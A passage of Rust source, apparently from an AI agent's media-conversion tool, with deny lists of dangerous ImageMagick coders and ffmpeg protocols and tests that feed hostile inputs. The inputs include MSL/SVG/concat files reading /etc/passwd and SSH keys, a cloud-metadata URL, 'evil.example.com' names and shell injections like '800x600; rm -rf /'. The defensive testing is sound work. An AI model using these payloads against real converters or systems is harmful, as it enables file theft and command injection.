    report_spawn(Spawned { pid: child.id(), owner, lifetime: LifetimeKind::Bounded, deadline_ms: Some(deadline), signature: Some("media version".into()) });
    let pgid = child.id() as i32;
    let start = std::time::Instant::now();
    let status = loop {
        match child.try_wait() {
            Ok(Some(s)) => break Some(s),
            Ok(None) if start.elapsed() < Duration::from_secs(5) => std::thread::sleep(Duration::from_millis(10)),
            _ => {
                // SAFETY: the group was created for this child (process_group(0)).
                unsafe { libc::killpg(pgid, libc::SIGKILL) };
                let _ = child.wait();
                break None;
            }
        }
    };
    let status = status?;
    if !status.success() {
        return None;
    }
    let mut out = String::new();
    child.stdout.take()?.take(4096).read_to_string(&mut out).ok()?;
    Some(out.lines().next().unwrap_or("").chars().take(120).collect())
}

/// Find the converters in `dirs` (first hit per engine wins). `magick` and `ffmpeg` must answer `-version`; `sips`
/// has no version flag and counts when it is an executable file. The legacy `convert` is never used.
pub fn detect_tools_in(dirs: &[PathBuf]) -> MediaTools {
    let mut tools = Vec::new();
    for e in [MediaEngine::Magick, MediaEngine::Sips, MediaEngine::Ffmpeg] {
        for d in dirs {
            let p = d.join(engine_binary(e));
            if !is_executable_file(&p) {
                continue;
            }
            let version = match e {
                MediaEngine::Sips => None,
                _ => match version_of(&p, "-version") {
                    Some(v) => Some(v),
                    None => continue,
                },
            };
            tools.push(MediaTool { engine: e, path: p.to_string_lossy().into_owned(), version });
            break;
        }
    }
    MediaTools { tools }
}

/// [`detect_tools_in`] over [`default_search_dirs`]. Blocking (a few `-version` runs): cache the answer.
pub fn detect_tools() -> MediaTools { detect_tools_in(&default_search_dirs()) }

// ───────────────────────── a converter started through bash ──────────────────

const IM_TOOLS: &[&str] = &["magick", "convert", "mogrify", "composite", "montage", "identify", "compare", "stream", "display", "animate", "import", "conjure", "magick-script"];
const CODER_PREFIXES: &[&str] = &[
    "msl:", "mvg:", "url:", "ephemeral:", "label:", "caption:", "text:", "inline:", "vid:", "clipboard:", "x:", "win:", "show:", "ps:", "ps2:", "ps3:", "eps:", "epsf:", "epsi:", "ept:", "pdf:", "xps:", "svg:",
    "msvg:", "rsvg:", "https:", "http:", "ftp:", "pipe:", "fd:", "scan:", "pango:", "ftp:", "gopher:", "data:",
];
const FFMPEG_SCHEMES: &[&str] = &["http:", "https:", "tcp:", "udp:", "rtmp:", "rtmps:", "rtsp:", "rtp:", "srt:", "ftp:", "sftp:", "pipe:", "concat:", "subfile:", "tls:", "crypto:", "data:", "gopher:", "mmsh:", "mmst:", "icecast:", "unix:", "async:", "cache:", "hls:", "ffrtmp"];

fn forbidden_im_arg(a: &str) -> Option<String> {
    let l = a.to_ascii_lowercase();
    let l = l.trim_start_matches(['"', '\'']);
    for p in CODER_PREFIXES {
        if l.starts_with(p) || l.contains(&format!("={p}")) {
            return Some(format!("the `{p}` coder reads other files, runs programs or uses the network"));
        }
    }
    if l.starts_with('@') || l.contains("label:@") || l.contains("caption:@") {
        return Some("`@file` makes the converter read a file list or script".into());
    }
    if matches!(l, "-script" | "-delegate" | "+delegate" | "-read-mask" | "-write-mask" | "-process") {
        return Some(format!("`{a}` runs scripts or programs"));
    }
    None
}

fn forbidden_ffmpeg_arg(a: &str) -> Option<String> {
    let l = a.to_ascii_lowercase();
    for p in FFMPEG_SCHEMES {
        if l.starts_with(p) {
            return Some(format!("the `{p}` protocol uses the network or reads other files"));
        }
    }
    if matches!(l.as_str(), "-safe" | "-protocol_whitelist" | "-protocol_blacklist" | "-dump_attachment" | "-attach") {
        return Some(format!("`{a}` weakens ffmpeg's file protections"));
    }
    if l.contains("movie=") || l.contains("amovie=") || l.contains("sendcmd") || l.contains("zmq") || l.contains("textfile=") || l.contains("subtitles=") && l.contains("..") {
        return Some("this filter reads other files".into());
    }
    None
}

/// ffmpeg formats that are a device: the camera, the microphone, the screen, the speakers, a window.
const FFMPEG_DEVICES: &[&str] = &["avfoundation", "audiotoolbox", "sdl", "sdl2", "opengl", "openal", "decklink"];
/// Protocols beyond [`FFMPEG_SCHEMES`]: they need no `//` behind the colon.
const FFMPEG_OTHER_SCHEMES: &[&str] = &["srtp:", "udplite:", "sctp:", "rist:", "rtmpe:", "rtmpt:", "rtmpte:", "rtmpts:", "gophers:", "httpproxy:", "ipfs:", "ipns:", "amqp:", "zmq:", "tee:", "concatf:", "fd:"];
/// Programs that only convert one file into another.
const CONVERTERS: &[&str] = &["sips", "djpeg", "cjpeg", "jpegtran", "cwebp", "dwebp", "afconvert", "afinfo"];

pub(crate) fn is_converter(name: &str) -> bool {
    CONVERTERS.contains(&name) || IM_TOOLS.contains(&name) || matches!(name, "ffmpeg" | "ffprobe" | "ffplay")
}

/// Classify a converter that an agent runs through `bash` (not through `convert_media`): `None` when the command
/// is not one. A coder, protocol or `@file` form that reads other files or the network is **denied** (it cannot be
/// approved from chat). Tools that turn one file of the workspace into another are development tools like `python` with
/// a script that does the same; ImageMagick, whose files can be programs, a device, a network address, several outputs in
/// one word (`-f tee`), a format nobody can tell and `sips --js` are asked about.
pub(crate) fn classify_media_command(cmd: &SimpleCommand) -> Option<Class> {
    let name = cmd.name();
    match name {
        "sips" if cmd.args().iter().any(|a| a.starts_with("-j") || a.starts_with("--j")) => return Some(Class::Ask("`sips --js` runs a script".into())),
        n if CONVERTERS.contains(&n) => return Some(Class::Dev),
        _ => {}
    }
    let (kind, refusal): (&str, fn(&str) -> Option<String>) = if IM_TOOLS.contains(&name) {
        ("ImageMagick", forbidden_im_arg)
    } else if matches!(name, "ffmpeg" | "ffprobe" | "ffplay") {
        ("ffmpeg", forbidden_ffmpeg_arg)
    } else {
        return None;
    };
    for a in cmd.args() {
        if let Some(why) = refusal(a) {
            return Some(Class::Deny(format!("`{name}`: {why}; use the convert_media tool")));
        }
    }
    let a = cmd.args();
    if a.iter().map(|a| a.to_ascii_lowercase()).any(|a| a.contains("://") || FFMPEG_OTHER_SCHEMES.iter().any(|s| a.starts_with(s))) {
        return Some(Class::Ask(format!("network access (`{name}`)")));
    }
    for (i, f) in a.iter().enumerate().skip(1).filter(|(i, _)| kind == "ffmpeg" && a[i - 1] == "-f") {
        let why = match f.to_ascii_lowercase().as_str() {
            _ if cmd.arg_is_dynamic(i + 1) => "a format that is only known when it runs, perhaps a device",
            "tee" => "several outputs in one word",
            d if FFMPEG_DEVICES.contains(&d) => "a device",
            _ => continue,
        };
        return Some(Class::Ask(format!("`{name}` uses {why} (`{f}`)")));
    }
    Some(match name {
        "ffmpeg" | "ffprobe" => Class::Dev,
        _ => Class::Ask(format!("runs `{name}` ({kind}); the convert_media tool does conversions with limits")),
    })
}

/// Which engine a program name belongs to (`magick`, `sips`, `ffmpeg`; not the legacy `convert`).
pub fn classify_tool(name: &str) -> Option<MediaEngine> {
    match name.rsplit('/').next().unwrap_or(name) {
        "magick" => Some(MediaEngine::Magick),
        "sips" => Some(MediaEngine::Sips),
        "ffmpeg" => Some(MediaEngine::Ffmpeg),
        _ => None,
    }
}

/// Is `ext` an output the planner can ever write?
pub fn is_output_ext(ext: &str) -> bool { IMAGE_OUT.contains(&ext) || AUDIO_OUT.contains(&ext) || VIDEO_OUT.contains(&ext) }

#[cfg(test)]
mod tests {
    use super::*;

    pub(super) const PNG: &[u8] = &[
        0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0, 0, 0, 0x0D, 0x49, 0x48, 0x44, 0x52, 0, 0, 0, 1, 0, 0, 0, 1, 8, 6, 0, 0, 0, 0x1F, 0x15, 0xC4, 0x89, 0, 0, 0, 0x0D, 0x49, 0x44, 0x41, 0x54, 0x78, 0x9C,
        0x63, 0x60, 0, 0, 0, 2, 0, 1, 0xE2, 0x21, 0xBC, 0x33, 0, 0, 0, 0, 0x49, 0x45, 0x4E, 0x44, 0xAE, 0x42, 0x60, 0x82,
    ];

    fn tool(e: MediaEngine) -> MediaTool {
        let p = match e {
            MediaEngine::Magick => "/opt/homebrew/bin/magick",
            MediaEngine::Sips => "/usr/bin/sips",
            MediaEngine::Ffmpeg => "/opt/homebrew/bin/ffmpeg",
        };
        MediaTool { engine: e, path: p.into(), version: None }
    }
    fn tools(es: &[MediaEngine]) -> MediaTools { MediaTools { tools: es.iter().map(|e| tool(*e)).collect() } }
    fn all() -> MediaTools { tools(&[MediaEngine::Magick, MediaEngine::Sips, MediaEngine::Ffmpeg]) }

    fn ci(i: &str, o: &str) -> ConvertInput { ConvertInput { input: i.into(), output: o.into(), resize: None, quality: None, at_seconds: None, max_seconds: None } }

    fn head_jpeg() -> Vec<u8> { vec![0xFF, 0xD8, 0xFF, 0xE0, 0, 0x10, b'J', b'F', b'I', b'F', 0] }
    fn head_gif() -> Vec<u8> { b"GIF89a\x01\x00\x01\x00".to_vec() }
    fn head_webp() -> Vec<u8> { b"RIFF\x10\x00\x00\x00WEBPVP8 ".to_vec() }
    fn head_bmp() -> Vec<u8> {
        let mut h = b"BM".to_vec();
        h.extend([0u8; 12]);
        h[2..6].copy_from_slice(&100u32.to_le_bytes());
        h.extend(40u32.to_le_bytes());
        h.extend([0u8; 12]);
        h
    }
    fn head_tiff() -> Vec<u8> { b"II*\0\x08\0\0\0".to_vec() }
    fn head_ico() -> Vec<u8> {
        let mut h = vec![0, 0, 1, 0, 1, 0, 16, 16, 0, 0, 1, 0, 32, 0];
        h.extend([0u8; 10]);
        h
    }
    fn head_heic() -> Vec<u8> { b"\0\0\0\x18ftypheic\0\0\0\0mif1heic".to_vec() }
    fn head_wav() -> Vec<u8> { mlc_protocol::media::pcm16_to_wav(&[0u8; 64], 24000, 1) }
    fn head_mp3() -> Vec<u8> { b"ID3\x04\0\0\0\0\0\0".to_vec() }
    fn head_mp4() -> Vec<u8> { b"\0\0\0\x20ftypisom\0\0\x02\0isomiso2".to_vec() }
    fn head_m4a() -> Vec<u8> { b"\0\0\0\x20ftypM4A \0\0\0\0M4A mp42".to_vec() }
    fn head_webm() -> Vec<u8> { vec![0x1A, 0x45, 0xDF, 0xA3, 0x9F, 0x42] }

    fn argv(c: &Cmd) -> Vec<&str> { c.argv.iter().map(String::as_str).collect() }

    // ── sniffing ─────────────────────────────────────────────────────────────

    #[test]
    fn sniffing_by_content_not_by_name() {
        for (h, mime, class) in [
            (PNG.to_vec(), "image/png", MediaClass::Image),
            (head_jpeg(), "image/jpeg", MediaClass::Image),
            (head_gif(), "image/gif", MediaClass::Image),
            (head_webp(), "image/webp", MediaClass::Image),
            (head_bmp(), "image/bmp", MediaClass::Image),
            (head_tiff(), "image/tiff", MediaClass::Image),
            (head_ico(), "image/x-icon", MediaClass::Image),
            (head_heic(), "image/heic", MediaClass::Image),
            (head_wav(), "audio/wav", MediaClass::Audio),
            (head_mp3(), "audio/mpeg", MediaClass::Audio),
            (head_m4a(), "audio/mp4", MediaClass::Audio),
            (head_mp4(), "video/mp4", MediaClass::Video),
            (head_webm(), "video/webm", MediaClass::Video),
        ] {
            let s = sniff_input(&h).unwrap_or_else(|e| panic!("{mime}: {e}"));
            assert_eq!((s.mime, s.class), (mime, class));
        }
    }

    #[test]
    fn text_and_other_files_named_like_media_are_refused() {
        let hostile: Vec<(&str, Vec<u8>)> = vec![
            ("msl script", b"<?xml version=\"1.0\"?>\n<image><read filename=\"/etc/passwd\"/><write filename=\"x.png\"/></image>".to_vec()),
            ("mvg script", b"push graphic-context\nviewbox 0 0 640 480\nimage over 0,0 0,0 'label:@/etc/hosts'\npop graphic-context\n".to_vec()),
            ("ffconcat playlist", b"ffconcat version 1.0\nfile '/etc/passwd'\n".to_vec()),
            ("ffmpeg concat list", b"file 'a.mp4'\nfile '/Users/x/.ssh/id_rsa'\n".to_vec()),
            ("m3u", b"#EXTM3U\n#EXTINF:1,x\nhttp://169.254.169.254/latest/meta-data/\n".to_vec()),
            ("svg", b"<svg xmlns=\"http://www.w3.org/2000/svg\"><image href=\"file:///etc/passwd\"/></svg>".to_vec()),
            ("svg with prolog", b"<?xml version=\"1.0\"?><svg xmlns=\"http://www.w3.org/2000/svg\"/>".to_vec()),
            ("html", b"<!doctype html><html></html>".to_vec()),
            ("pdf", b"%PDF-1.7\n".to_vec()),
            ("zip", b"PK\x03\x04rest".to_vec()),
            ("gzip", vec![0x1F, 0x8B, 8, 0]),
            ("empty", vec![]),
            ("plain text", b"hello world, this is not a png".to_vec()),
            ("nul bytes", vec![0, 0, 0, 0, 0, 0, 0, 0]),
            ("postscript", b"%!PS-Adobe-3.0 EPSF-3.0\n".to_vec()),
            ("elf", b"\x7fELF\x02\x01\x01".to_vec()),
        ];
        for (what, h) in hostile {
            assert!(sniff_input(&h).is_err(), "{what} must not sniff as media");
            for name in ["a.png", "a.jpg", "a.mp3", "a.mp4", "a.gif"] {
                let r = plan(&h, &ci(name, "out.jpg"), &all());
                assert!(r.is_err(), "{what} named {name} must be refused, got {r:?}");
            }
        }
    }

    // ── argv of each engine ─────────────────────────────────────────────────

    #[test]
    fn magick_argv() {
        let mut c = ci("in/pic.png", "out/pic.jpg");
        c.resize = Some("800x600".into());
        c.quality = Some(85);
        let cmds = plan(PNG, &c, &all()).unwrap();
        assert_eq!(cmds[0].engine, MediaEngine::Magick);
        assert_eq!(
            argv(&cmds[0]),
            [
                "-limit", "memory", "512MiB", "-limit", "map", "1GiB", "-limit", "disk", "2GiB", "-limit", "time", "60", "-limit", "width", "16KP", "-limit", "height", "16KP", "-quiet",
                "png:in/pic.png[0]", "-auto-orient", "-resize", "800x600", "-quality", "85", "jpeg:out/pic.jpg"
            ]
        );
        assert!(cmds[0].needs_magick_policy);
        assert_eq!(cmds[0].program, "/opt/homebrew/bin/magick");
        // the forced coder follows the sniffed type, not the name
        let cmds = plan(&head_jpeg(), &ci("really-a-jpeg.png", "o.png"), &all()).unwrap();
        assert!(cmds[0].argv.contains(&"jpeg:really-a-jpeg.png[0]".to_string()), "{:?}", cmds[0].argv);
        assert!(cmds[0].notes.is_empty() || cmds[0].notes.iter().all(|n| !n.contains("named")), "same class: no rename note");
    }

    #[test]
    fn sips_argv_and_what_it_cannot_do() {
        let only = tools(&[MediaEngine::Sips]);
        let mut c = ci("a.png", "b.jpg");
        c.quality = Some(70);
        c.resize = Some("800x".into());
        let cmds = plan(PNG, &c, &only).unwrap();
        assert_eq!(argv(&cmds[0]), ["-s", "format", "jpeg", "-s", "formatOptions", "70", "--resampleWidth", "800", "a.png", "--out", "b.jpg"]);
        c.resize = Some("x600".into());
        assert!(argv(&plan(PNG, &c, &only).unwrap()[0]).windows(2).any(|w| w == ["--resampleHeight", "600"]));
        // sips cannot fit into a box or scale by percent, cannot write webp or ico
        for r in ["800x600", "50%"] {
            c.resize = Some(r.into());
            let e = plan(PNG, &c, &only).unwrap_err();
            assert!(e.contains("sips") && e.contains("resize"), "{e}");
        }
        for o in ["o.webp", "o.ico"] {
            let e = plan(PNG, &ci("a.png", o), &only).unwrap_err();
            assert!(e.contains("no converter for png to"), "{e}");
        }
        assert!(plan(PNG, &ci("a.png", "o.heic"), &only).is_ok());
        assert!(plan(PNG, &ci("a.png", "o.tif"), &only).is_ok());
        // with ffmpeg also present a box resize falls through to it
        let both = tools(&[MediaEngine::Sips, MediaEngine::Ffmpeg]);
        c.resize = Some("800x600".into());
        let cmds = plan(PNG, &c, &both).unwrap();
        assert_eq!(cmds.iter().map(|c| c.engine).collect::<Vec<_>>(), [MediaEngine::Ffmpeg]);
    }

    #[test]
    fn ffmpeg_argv_per_kind() {
        let only = tools(&[MediaEngine::Ffmpeg]);
        let pre = ["-hide_banner", "-nostdin", "-loglevel", "error", "-protocol_whitelist", "file", "-max_alloc", "1073741824"];
        // image to image
        let mut c = ci("a.png", "b.jpg");
        c.resize = Some("800x600".into());
        c.quality = Some(100);
        let cmd = &plan(PNG, &c, &only).unwrap()[0];
        let want: Vec<&str> = pre.iter().copied().chain(["-i", "file:a.png", "-sn", "-dn", "-an", "-frames:v", "1", "-q:v", "2", "-vf", "scale=800:600:force_original_aspect_ratio=decrease", "-fs", "67108864", "-y", "file:b.jpg"]).collect();
        assert_eq!(argv(cmd), want);
        // video poster: -ss before -i, default 1 s
        let cmd = &plan(&head_mp4(), &ci("v.mp4", "poster.png"), &only).unwrap()[0];
        let want: Vec<&str> = pre.iter().copied().chain(["-ss", "1", "-i", "file:v.mp4", "-sn", "-dn", "-an", "-frames:v", "1", "-fs", "67108864", "-y", "file:poster.png"]).collect();
        assert_eq!(argv(cmd), want);
        let mut c = ci("v.mp4", "poster.png");
        c.at_seconds = Some(12.5);
        assert!(argv(&plan(&head_mp4(), &c, &only).unwrap()[0]).windows(2).any(|w| w == ["-ss", "12.5"]));
        // audio
        let mut c = ci("a.wav", "a.mp3");
        c.max_seconds = Some(30.0);
        c.quality = Some(100);
        let cmd = &plan(&head_wav(), &c, &only).unwrap()[0];
        let want: Vec<&str> = pre.iter().copied().chain(["-i", "file:a.wav", "-sn", "-dn", "-vn", "-t", "30", "-q:a", "0", "-fs", "104857600", "-y", "file:a.mp3"]).collect();
        assert_eq!(argv(cmd), want);
        c.output = "a.m4a".into();
        c.quality = Some(1);
        assert!(argv(&plan(&head_wav(), &c, &only).unwrap()[0]).windows(2).any(|w| w == ["-b:a", "32k"]));
        c.output = "a.flac".into();
        let cmd = &plan(&head_wav(), &c, &only).unwrap()[0];
        assert!(!cmd.argv.iter().any(|a| a.starts_with("-q:a") || a.starts_with("-b:a")) && cmd.notes.iter().any(|n| n.contains("lossless")));
        // video to video, percent resize, extract audio from video
        let mut c = ci("v.mp4", "v.webm");
        c.resize = Some("50%".into());
        c.quality = Some(50);
        let cmd = &plan(&head_mp4(), &c, &only).unwrap()[0];
        assert!(argv(cmd).windows(2).any(|w| w == ["-vf", "scale=trunc(iw*50/200)*2:trunc(ih*50/200)*2"]));
        assert_eq!(cmd.timeout, Duration::from_secs(300));
        assert!(cmd.notes.iter().any(|n| n.contains("quality is ignored for video")));
        assert!(plan(&head_mp4(), &ci("v.mp4", "a.mp3"), &only).unwrap()[0].argv.contains(&"-vn".to_string()));
        // video to gif is cut at 10 s
        let cmd = &plan(&head_mp4(), &ci("v.mp4", "v.gif"), &only).unwrap()[0];
        assert!(argv(cmd).windows(2).any(|w| w == ["-vf", "fps=10"]) && argv(cmd).windows(2).any(|w| w == ["-t", "10"]));
        // an image cannot become a video or audio; audio cannot become video
        for (h, o) in [(PNG.to_vec(), "x.mp4"), (PNG.to_vec(), "x.mp3"), (head_wav(), "x.mp4"), (head_wav(), "x.png"), (head_mp3(), "x.gif")] {
            assert!(plan(&h, &ci("in.bin", o), &only).is_err(), "{o}");
        }
    }

    #[test]
    fn engine_order_and_graceful_degradation() {
        let names = |t: &MediaTools, h: &[u8], o: &str| plan(h, &ci("in.bin", o), t).map(|c| c.iter().map(|c| c.engine).collect::<Vec<_>>());
        use MediaEngine::*;
        assert_eq!(names(&all(), PNG, "o.jpg").unwrap(), [Magick, Sips, Ffmpeg]);
        assert_eq!(names(&all(), PNG, "o.webp").unwrap(), [Magick, Ffmpeg], "sips cannot write webp");
        assert_eq!(names(&tools(&[Sips, Ffmpeg]), PNG, "o.jpg").unwrap(), [Sips, Ffmpeg]);
        assert_eq!(names(&tools(&[Ffmpeg]), PNG, "o.jpg").unwrap(), [Ffmpeg]);
        assert_eq!(names(&tools(&[Magick]), head_heic().as_slice(), "o.png").unwrap(), [Magick]);
        assert_eq!(names(&all(), &head_mp4(), "o.png").unwrap(), [Ffmpeg], "video poster is ffmpeg only");
        assert_eq!(names(&all(), &head_wav(), "o.mp3").unwrap(), [Ffmpeg]);
        // nothing able and installed: the message says what is
        let e = names(&tools(&[Sips]), &head_heic(), "o.webp").unwrap_err();
        assert!(e.starts_with("no converter for heic to webp: available: sips"), "{e}");
        let e = names(&MediaTools::default(), PNG, "o.jpg").unwrap_err();
        assert!(e.contains("no converters found") && e.contains("ImageMagick") && e.contains("ffmpeg"), "{e}");
        let e = names(&tools(&[Sips]), &head_wav(), "o.mp3").unwrap_err();
        assert!(e.contains("available: sips") && e.contains("needs ffmpeg"), "{e}");
        // the converters themselves are the only thing consulted: a legacy `convert` is not a tool
        assert_eq!(classify_tool("convert"), None);
        assert_eq!(classify_tool("/opt/homebrew/bin/magick"), Some(Magick));
    }

    #[test]
    fn content_beats_the_claimed_extension_and_says_so() {
        let cmds = plan(&head_wav(), &ci("sound.png", "o.mp3"), &all()).unwrap();
        assert_eq!(cmds[0].engine, MediaEngine::Ffmpeg);
        assert!(cmds[0].notes.iter().any(|n| n.contains("named .png") && n.contains("Audio")), "{:?}", cmds[0].notes);
    }

    // ── hostile text in every slot ──────────────────────────────────────────

    #[test]
    fn no_special_coder_option_protocol_or_pattern_rides_in_a_name() {
        let bad_names = [
            "msl:x.png", "MSL:x.png", "mvg:x.png", "url:http://x/a.png", "ephemeral:x.png", "label:hello.png", "text:x.png", "inline:x.png", "vid:x.png", "clipboard:x.png", "x:x.png", "ps:x.png", "pdf:x.png", "http://evil.example.com/a.png",
            "https://evil.example.com/a.png", "ftp://h/a.png", "file:///etc/passwd", "pipe:1", "concat:a.png|b.png", "subfile,,start,0,end,1,,:a.png", "a.png@list.txt", "@list.txt", "@/etc/passwd", "label:@x", "x.png[0]",
            "x[0].png", "x%d.png", "x%[fx:1].png", "x*.png", "x?.png", "x{1,2}.png", "x|y.png", "x;y.png", "x&y.png", "x$(id).png", "x`id`.png", "x'y.png", "x\"y.png", "x\ny.png", "x\ty.png", "x\\y.png", "x<y.png", "x>y.png",
            "-write.png", "-read.png", "--help", "-profile", "-script.png", "-fx.png", "+x.png", "..", "../x.png", "a/../../x.png", "/abs.png", "./", ".git/x.png", "dir/.git/config.png", "dir/.GIT/x.png", " lead.png", "trail /x.png",
            "", "x\u{202e}gnp.png", "x\u{200b}.png", "x\0y.png", "x~y.png", "x#y.png", "x=y.png", "x!y.png", "x^y.png",
        ];
        for n in bad_names {
            // as input and as output, with every engine present
            let as_in = plan(PNG, &ci(n, "ok.jpg"), &all());
            let as_out = plan(PNG, &ci("ok.png", n), &all());
            assert!(as_in.is_err(), "input {n:?} must be refused");
            assert!(as_out.is_err(), "output {n:?} must be refused");
        }
        // and the good neighbours of those names are fine
        // `a//b.png` is cleaned to `a/b.png` before anything is built.
        assert_eq!(plan(PNG, &ci("a//b.png", "ok.jpg"), &all()).unwrap()[0].input, "a/b.png");
        for n in ["a.png", "dir/a b.png", "a-b_c.d.png", "deep/er/x (1).png", "é.png", "a,b+c.png"] {
            assert!(plan(PNG, &ci(n, "ok.jpg"), &all()).is_ok(), "{n:?}");
        }
    }

    #[test]
    fn option_values_are_numbers_only() {
        for r in ["800x600; rm -rf /", "800x600>", "800x600^", "800x600!", "800 x 600", "%", "0%", "5000%", "x", "-5x5", "1e3x2", "800x600x1", "800", "50%%", "\0", "99999x1", "50% ", "msl:x"] {
            let mut c = ci("a.png", "b.jpg");
            c.resize = Some(r.into());
            assert!(plan(PNG, &c, &all()).is_err(), "resize {r:?}");
        }
        for q in [0u8, 101, 255] {
            let mut c = ci("a.png", "b.jpg");
            c.quality = Some(q);
            assert!(plan(PNG, &c, &all()).is_err());
        }
        for s in [f64::NAN, f64::INFINITY, -1.0, 90_000.0] {
            let mut c = ci("v.mp4", "p.png");
            c.at_seconds = Some(s);
            assert!(plan(&head_mp4(), &c, &all()).is_err(), "at {s}");
            let mut c = ci("v.mp4", "a.mp3");
            c.max_seconds = Some(s);
            assert!(plan(&head_mp4(), &c, &all()).is_err(), "max {s}");
        }
        for o in ["x.svg", "x.pdf", "x.html", "x.exe", "x.sh", "x", "x.", ".png", "x.png.sh", "x.msl", "x.mvg", "x.txt", "x.ps"] {
            assert!(plan(PNG, &ci("a.png", o), &all()).is_err(), "output {o}");
        }
        assert!(plan(PNG, &ci("a.png", "a.png"), &all()).is_err(), "same file");
    }

    /// Every planned command, for every input kind, output format and option, has only argument shapes the engine
    /// grammar allows and none of the forbidden tokens.
    #[test]
    fn every_planned_command_passes_the_audit_and_has_no_forbidden_token() {
        let heads: Vec<(&str, Vec<u8>)> = vec![
            ("png", PNG.to_vec()),
            ("jpg", head_jpeg()),
            ("gif", head_gif()),
            ("webp", head_webp()),
            ("bmp", head_bmp()),
            ("tiff", head_tiff()),
            ("ico", head_ico()),
            ("heic", head_heic()),
            ("wav", head_wav()),
            ("mp3", head_mp3()),
            ("m4a", head_m4a()),
            ("mp4", head_mp4()),
            ("webm", head_webm()),
        ];
        let forbidden = ["msl:", "mvg:", "url:", "ephemeral:", "http", "ftp:", "label:", "@", "-write", "-read", "-profile", "-script", "-fx", "-delegate", "-format", "-define", "-filter_complex", "-lavfi", "-f ", "concat", "lavfi", "pipe:", "%["];
        let outs: Vec<&str> = IMAGE_OUT.iter().chain(AUDIO_OUT).chain(VIDEO_OUT).copied().collect();
        let mut planned = 0;
        for (name, h) in &heads {
            for o in &outs {
                for resize in [None, Some("800x600"), Some("800x"), Some("x600"), Some("50%")] {
                    for quality in [None, Some(1u8), Some(50), Some(100)] {
                        for (at, max) in [(None, None), (Some(3.5), Some(30.0))] {
                            let c = ConvertInput { input: format!("in/x.{name}"), output: format!("out/y.{o}"), resize: resize.map(String::from), quality, at_seconds: at, max_seconds: max };
                            let Ok(cmds) = plan(h, &c, &all()) else { continue };
                            for cmd in cmds {
                                planned += 1;
                                audit_argv(cmd.engine, &cmd.argv).unwrap_or_else(|e| panic!("{name}->{o} {resize:?} {quality:?}: {e}: {:?}", cmd.argv));
                                for a in &cmd.argv {
                                    let l = a.to_ascii_lowercase();
                                    for f in forbidden {
                                        assert!(!l.contains(f), "{name}->{o}: {a} contains {f}: {:?}", cmd.argv);
                                    }
                                }
                                assert!(cmd.max_output_bytes <= HARD_MAX_BYTES && cmd.timeout <= Duration::from_secs(300));
                                // the line round-trips through bash as exactly these words
                                if planned % 97 == 0 {
                                    let out = std::process::Command::new("/bin/bash").arg("-c").arg(format!("printf '%s\\n' {}", cmd.command())).output().unwrap();
                                    let words: Vec<String> = String::from_utf8_lossy(&out.stdout).lines().map(String::from).collect();
                                    assert_eq!(words.len(), cmd.argv.len() + 1);
                                }
                            }
                        }
                    }
                }
            }
        }
        assert!(planned > 500, "matrix too small: {planned}");
    }

    #[test]
    fn audit_rejects_what_the_planner_never_builds() {
        let v = |a: &[&str]| a.iter().map(|s| s.to_string()).collect::<Vec<_>>();
        let good_magick = ["-limit", "memory", "512MiB", "-quiet", "png:a.png[0]", "jpeg:b.jpg"];
        assert!(audit_argv(MediaEngine::Magick, &v(&good_magick)).is_ok());
        for bad in [
            vec!["-quiet", "msl:a.png[0]", "jpeg:b.jpg"],
            vec!["-quiet", "png:a.png[0]", "msl:b.jpg"],
            vec!["-quiet", "png:a.png", "jpeg:b.jpg"],
            vec!["-quiet", "a.png[0]", "jpeg:b.jpg"],
            vec!["-quiet", "png:@list[0]", "jpeg:b.jpg"],
            vec!["-quiet", "png:a.png[0]", "jpeg:b.jpg", "-write", "/tmp/x.png"],
            vec!["-quiet", "png:a.png[0]", "-write", "x.png", "jpeg:b.jpg"],
            vec!["-quiet", "png:a.png[0]", "-profile", "/etc/passwd", "jpeg:b.jpg"],
            vec!["-quiet", "png:a.png[0]", "-fx", "u", "jpeg:b.jpg"],
            vec!["-quiet", "png:a.png[0]", "-format", "%[fx:1]", "jpeg:b.jpg"],
            vec!["-quiet", "png:a.png[0]", "-define", "x=y", "jpeg:b.jpg"],
            vec!["-quiet", "png:a.png[0]", "-set", "comment", "x", "jpeg:b.jpg"],
            vec!["-quiet", "png:a.png[0]", "-delegate", "x", "jpeg:b.jpg"],
            vec!["-quiet", "png:a.png[0]", "-resize", "800x600; id", "jpeg:b.jpg"],
            vec!["-quiet", "png:a.png[0]", "-quality", "9999", "jpeg:b.jpg"],
            vec!["-limit", "memory", "x", "png:a.png[0]", "jpeg:b.jpg"],
            vec!["-limit", "policy", "1", "png:a.png[0]", "jpeg:b.jpg"],
            vec!["png:a.png[0]", "jpeg:b.jpg", "jpeg:c.jpg"],
            vec!["png:a.png[0]"],
            vec!["png:a:b.png[0]", "jpeg:b.jpg"],
            vec!["png:a.png[0]", "jpeg:b\n.jpg"],
            vec!["png:../a.png[0]", "jpeg:b.jpg"],
            vec!["png:/etc/passwd[0]", "jpeg:b.jpg"],
        ] {
            assert!(audit_argv(MediaEngine::Magick, &v(&bad)).is_err(), "magick {bad:?}");
        }
        let good_ff = ["-hide_banner", "-nostdin", "-protocol_whitelist", "file", "-i", "file:a.png", "-y", "file:b.jpg"];
        assert!(audit_argv(MediaEngine::Ffmpeg, &v(&good_ff)).is_ok());
        for bad in [
            vec!["-protocol_whitelist", "file,http", "-i", "file:a.png", "file:b.jpg"],
            vec!["-i", "file:a.png", "file:b.jpg"],
            vec!["-protocol_whitelist", "file", "-i", "a.png", "file:b.jpg"],
            vec!["-protocol_whitelist", "file", "-i", "http://x/a.png", "file:b.jpg"],
            vec!["-protocol_whitelist", "file", "-i", "concat:a.png|b.png", "file:b.jpg"],
            vec!["-protocol_whitelist", "file", "-f", "concat", "-i", "file:a.txt", "file:b.jpg"],
            vec!["-protocol_whitelist", "file", "-f", "lavfi", "-i", "file:a.png", "file:b.jpg"],
            vec!["-protocol_whitelist", "file", "-i", "file:a.png", "-i", "file:c.png", "file:b.jpg"],
            vec!["-protocol_whitelist", "file", "-i", "file:a.png", "-filter_complex", "movie=/etc/passwd", "file:b.jpg"],
            vec!["-protocol_whitelist", "file", "-i", "file:a.png", "-vf", "movie=/etc/passwd", "file:b.jpg"],
            vec!["-protocol_whitelist", "file", "-i", "file:a.png", "-vf", "scale=1:1,drawtext=textfile=/etc/passwd", "file:b.jpg"],
            vec!["-protocol_whitelist", "file", "-i", "file:a.png", "-lavfi", "x", "file:b.jpg"],
            vec!["-protocol_whitelist", "file", "-i", "file:a.png", "-attach", "/etc/passwd", "file:b.jpg"],
